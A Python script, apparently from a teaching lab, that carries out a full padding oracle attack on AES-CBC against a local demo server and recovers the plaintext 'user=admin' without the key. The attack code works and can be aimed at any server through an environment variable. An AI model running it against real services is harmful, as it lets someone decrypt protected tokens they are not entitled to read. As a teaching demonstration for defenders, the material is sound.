#!/usr/bin/env python3
"""
Padding Oracle Attack - Python Implementation

This script demonstrates a practical Padding Oracle Attack on AES-128-CBC encryption.

THEORY:
-------
In CBC mode, decryption works as:
  P[i] = D(C[i]) XOR C[i-1]
  
where D is the block cipher decryption, P is plaintext, and C is ciphertext.

The vulnerability occurs because:
1. The server validates padding after decryption
2. The server leaks whether padding is valid or not
3. An attacker can modify C[i-1] to create valid padding
4. Using this oracle, the attacker can recover P[i] without knowing K

ATTACK ALGORITHM:
----------------
For each plaintext byte (working backwards from last byte to first):
1. Modify the previous ciphertext block byte-by-byte
2. For each modification, ask the oracle "Is padding valid?"
3. When padding becomes valid, we've found the plaintext byte
4. Use XOR to calculate the recovered byte

The key insight:
  When P XOR (modified_byte) = padding_value
  Then modified_byte = P XOR padding_value
  Therefore P = modified_byte XOR padding_value
"""

import requests
import sys
import os
from typing import Optional

# ============================================================================
# CONFIGURATION
# ============================================================================

# Target server configuration
# Override with environment variable when needed, e.g.:
# SERVER_URL=http://localhost:3002 python3 attacker/attack.py
SERVER_URL = os.getenv('SERVER_URL', 'http://localhost:3000')
BLOCK_SIZE = 16  # AES block size in bytes

# ============================================================================
# ORACLE FUNCTION - THE CORE OF THE ATTACK
# ============================================================================

def oracle(token: str) -> bool:
  """
  The Padding Oracle - queries the server to check if padding is valid.
  
  This is the fundamental building block of the attack.
  We can call this function to ask: "Does this ciphertext have valid padding?"
  
  Args:
    token: Encrypted data in format "hex_iv:hex_ciphertext"
    
  Returns:
    True if padding is valid, False otherwise
  """
  try:
    response = requests.post(
      f'{SERVER_URL}/decrypt',
      json={'token': token},
      timeout=5
    )
    result = response.json()
    # The server returns "Valid padding" when padding is correct
    return result.get('message') == 'Valid padding'
  except Exception as e:
    print(f'[!] Oracle error: {e}')
    return False


# ============================================================================
# ATTACK IMPLEMENTATION
# ============================================================================

def hex_to_bytes(hex_str: str) -> bytes:
  """Convert hex string to bytes."""
  return bytes.fromhex(hex_str)


def bytes_to_hex(data: bytes) -> str:
  """Convert bytes to hex string."""
  return data.hex()


def attack_block(
  iv: bytes,
  ciphertext: bytes,
  block_index: int = 0
) -> Optional[str]:
  """
  Recover the plaintext of a single block using the padding oracle attack.
  
  Works backwards from the last byte to the first byte of the block.
  
  Args:
    iv: The initialization vector (for first block) or previous ciphertext block
    ciphertext: The ciphertext block to decrypt
    block_index: Index of the block (for logging)
    
  Returns:
    The recovered plaintext as a string, or None if recovery fails
  """
  
  intermediate = [0] * BLOCK_SIZE
  plaintext = [0] * BLOCK_SIZE

  # Work from right-to-left so each solved byte can be forced to new padding values.
  for padding_value in range(1, BLOCK_SIZE + 1):
    position = BLOCK_SIZE - padding_value
    crafted_prev = bytearray(iv)

    # Force already-solved suffix bytes to decrypt to the current padding value.
    for j in range(position + 1, BLOCK_SIZE):
      crafted_prev[j] = intermediate[j] ^ padding_value

    print(f'  [*] Block {block_index}, Position {position} (padding={padding_value})', end=' ... ')
    found = False

    for guess in range(256):
      crafted_prev[position] = guess
      token = f'{bytes_to_hex(bytes(crafted_prev))}:{bytes_to_hex(ciphertext)}'

      if not oracle(token):
        continue

      # Avoid a common false positive for the last byte (padding=1).
      if padding_value == 1 and position > 0:
        verification_prev = bytearray(crafted_prev)
        verification_prev[position - 1] ^= 1
        verification_token = f'{bytes_to_hex(bytes(verification_prev))}:{bytes_to_hex(ciphertext)}'
        if not oracle(verification_token):
          continue

      intermediate[position] = guess ^ padding_value
      plaintext[position] = intermediate[position] ^ iv[position]
      found = True
      byte_value = plaintext[position]
      printable = chr(byte_value) if 32 <= byte_value < 127 else '?'
      print(f'OK (byte: 0x{byte_value:02x} / {printable})')
      break

    if not found:
      print('FAILED')
      return None

  return bytes(plaintext).decode('utf-8', errors='replace')


def main():
  """Main attack execution."""
  print("""
╔════════════════════════════════════════════════════════════════╗
║           Padding Oracle Attack - Python Attacker              ║
║        Recovering plaintext from CBC-mode ciphertext           ║
╚════════════════════════════════════════════════════════════════╝
  """)
  
  # Step 1: Fetch the encrypted token from the server
  print('[1] Fetching encrypted token from vulnerable server...')
  try:
    response = requests.get(f'{SERVER_URL}/token', timeout=5)
    token_data = response.json()
    encrypted_token = token_data['token']
    print(f'    ✓ Encrypted token received: {encrypted_token[:50]}...')
  except Exception as e:
    print(f'    [!] Failed to fetch token: {e}')
    sys.exit(1)
  
  # Step 2: Parse the token into IV and ciphertext
  print('\n[2] Parsing token structure...')
  try:
    parts = encrypted_token.split(':')
    if len(parts) != 2:
      print('    [!] Invalid token format')
      sys.exit(1)
    
    iv = hex_to_bytes(parts[0])
    ciphertext = hex_to_bytes(parts[1])
    
    print(f'    ✓ IV length: {len(iv)} bytes')
    print(f'    ✓ Ciphertext length: {len(ciphertext)} bytes')
    print(f'    ✓ Number of blocks: {len(ciphertext) // BLOCK_SIZE}')
  except Exception as e:
    print(f'    [!] Failed to parse token: {e}')
    sys.exit(1)
  
  # Step 3: Perform the padding oracle attack on the first (and only) block
  print('\n[3] Launching Padding Oracle Attack using the oracle...')
  print('    Querying server for padding information...')
  print()
  
  plaintext = attack_block(iv, ciphertext, block_index=0)
  
  if plaintext is None:
    print('\n[!] Attack failed!')
    sys.exit(1)
  
  # Step 4: Display results
  print(f'\n{"="*64}')
  print('[✓] ATTACK SUCCESSFUL!')
  print(f'{"="*64}')
  print(f'\nOriginal ciphertext: {encrypted_token[:40]}...')
  print(f'Recovered plaintext: {plaintext}')
  print(f'\nThe server encrypted "user=admin", and we decrypted it')
  print(f'without knowing the encryption key!')
  print(f'\nThis demonstrates why:')
  print(f'  ✗ Never leak padding information (even indirectly)')
  print(f'  ✓ Always use authenticated encryption (AES-GCM, ChaCha20-Poly1305)')
  print(f'  ✓ Use constant-time error handling')


if __name__ == '__main__':
  main()
